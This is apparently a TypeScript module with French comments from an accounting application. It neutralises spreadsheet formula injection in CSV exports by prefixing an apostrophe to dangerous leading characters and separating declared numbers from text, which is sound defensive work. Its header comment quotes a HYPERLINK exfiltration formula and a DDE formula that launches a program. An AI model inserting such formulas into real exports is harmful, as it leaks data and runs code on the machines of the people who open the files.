// LE CSV QU'UN TABLEUR OUVRE : LA NEUTRALISATION DES FORMULES (CWE-1236, « Improper Neutralization of Formula Elements in a CSV
// File » ; OWASP, « CSV Injection », https://owasp.org/www-community/attacks/CSV_Injection).
//
// Les états que l'application rend en CSV (la piste d'audit, les règlements, la DAS2, l'inventaire, l'état des écritures libres,
// le détail de l'e-reporting, les ventes par client, la réception des dossiers, le modèle de plan du cabinet) sont faits pour être
// OUVERTS dans Excel ou LibreOffice. Plusieurs de leurs cellules portent un texte que l'application n'a pas écrit : le libellé
// de banque d'un mouvement (écrit par l'ÉMETTEUR d'un virement, donc par un tiers), le tiers lu par l'OCR sur une pièce, le nom
// d'un fichier déposé, le nom d'un client. Un tableur lit comme une FORMULE une cellule qui commence par « = », « + », « - » ou
// « @ » : « =HYPERLINK("https://…?d="&A2;"Cliquez") » envoie la ligne ailleurs, « =cmd|' /C calc'!A0 » (DDE) lance un programme
// sur un poste qui l'accepte. L'entrée est donc HOSTILE.
//
// LA RÈGLE, CELLE D'OWASP : une cellule de TEXTE qui commence par « = », « + », « - », « @ », une tabulation (0x09) ou un retour
// chariot (0x0D) est préfixée d'une apostrophe et mise entre guillemets, ses guillemets doublés — le tableur la montre comme
// texte (l'apostrophe reste visible : c'est le prix, connu, de la règle). OWASP rappelle que le séparateur et les guillemets
// comptent aussi : un « ; » ou un « " » pris au texte ouvrirait une NOUVELLE cellule qui commencerait par le caractère dangereux —
// d'où les guillemets, que `champCsvPourTableur` pose comme le faisait `champCsv` (pisteAudit.ts), dont il reprend la règle.
//
// LES BLANCS EN TÊTE : le champ est d'abord ramené à une ligne et rogné (comme hier : un saut de ligne devient une espace, les
// blancs des bords partent — `trim` retire aussi l'espace insécable et les autres blancs d'Unicode), PUIS son premier caractère
// est jugé. « ␠=1+1 » est donc neutralisé : un tableur qui rogne les blancs à l'import (l'option « Supprimer les espaces » de
// LibreOffice) y verrait sinon une formule. Les variantes pleine chasse (« ＝ ») ne sont pas retenues : aucune des sources
// publiques lues ne les nomme.
//
// UN NOMBRE N'EST PAS UN TEXTE, ET SE DÉCIDE PAR LE TYPE, JAMAIS PAR LE TEXTE : un montant négatif que l'application compose
// (« -12,50 ») doit rester un nombre que le tableur additionne ; un libellé de banque « -12,50 », écrit par un tiers, doit être
// neutralisé. La cellule se déclare donc à l'appel : une chaîne est un TEXTE, `nombreCsv(…)` un NOMBRE. Un nombre déclaré qui
// n'a pas la forme d'un nombre (un signe, des chiffres, une virgule décimale) tombe du côté fermé : il est traité en texte.
//
// Un champ innocent (qui ne commence par aucun de ces caractères) sort à l'octet près comme de `champCsv` : les états d'hier ne
// changent que sur les cellules dangereuses. Les fichiers qu'un PROGRAMME relit (le FEC, les profils ACD, Quadra, TRA et le texte
// délimité, l'export d'une fiche client que l'import relit) ne passent PAS par ici : ils doivent rester fidèles à l'octet, et le
// scanner `csvPourTableur.test.ts` les nomme un par un avec leur raison.

/** Les caractères qui, en tête d'une cellule, la font lire comme une formule (OWASP, « CSV Injection »). */
export const DEBUTS_DE_FORMULE: readonly string[] = ['=', '+', '-', '@', '\t', '\r']

/** Une cellule NOMBRE, composée par l'application (un montant à virgule décimale, un compte) — jamais un texte lu. */
export interface NombreCsv { readonly nombreCsv: string }

/** Déclare une cellule comme un nombre composé par l'application : elle part telle quelle si elle en a la forme. */
export const nombreCsv = (texte: string): NombreCsv => ({ nombreCsv: texte })

/** Une cellule d'un état CSV : une chaîne est un TEXTE (neutralisé au besoin), `nombreCsv(…)` un NOMBRE. */
export type CelluleCsv = string | NombreCsv

// Un signe facultatif, des chiffres, une virgule décimale facultative : la forme des montants que l'application écrit
// (`toFixed(2)` à virgule, `montantDeLEtat`, `texteDesCentimes`) et des comptes. Rien d'autre ne passe pour un nombre.
const FORME_D_UN_NOMBRE = /^-?\d+(?:,\d+)?$/

/** Un champ TEXTE d'un CSV destiné à un tableur : ramené à une ligne, rogné, neutralisé s'il commence comme une formule. */
export function champCsvPourTableur(valeur: string): string {
  // Un libellé venu de l'OCR contient des sauts de ligne et des guillemets ; sans neutralisation ils coupent la ligne en deux
  // et le fichier devient structurellement faux (même piège que le FEC).
  const propre = valeur.replace(/[\r\n]+/g, ' ').trim()
  if (propre !== '' && DEBUTS_DE_FORMULE.includes(propre[0])) return `"'${propre.replace(/"/g, '""')}"`
  return propre.includes(';') || propre.includes('"') ? `"${propre.replace(/"/g, '""')}"` : propre
}

/** Une cellule : un nombre déclaré et qui en a la forme part tel quel, tout le reste passe par `champCsvPourTableur`. */
export function celluleCsvPourTableur(cellule: CelluleCsv): string {
  if (typeof cellule === 'string') return champCsvPourTableur(cellule)
  return FORME_D_UN_NOMBRE.test(cellule.nombreCsv) ? cellule.nombreCsv : champCsvPourTableur(cellule.nombreCsv)
}

/** Une ligne d'un état CSV : chaque cellule par `celluleCsvPourTableur`, le point-virgule entre elles (Excel en français). */
export function ligneCsvPourTableur(cellules: readonly CelluleCsv[]): string {
  return cellules.map(celluleCsvPourTableur).join(';')
}
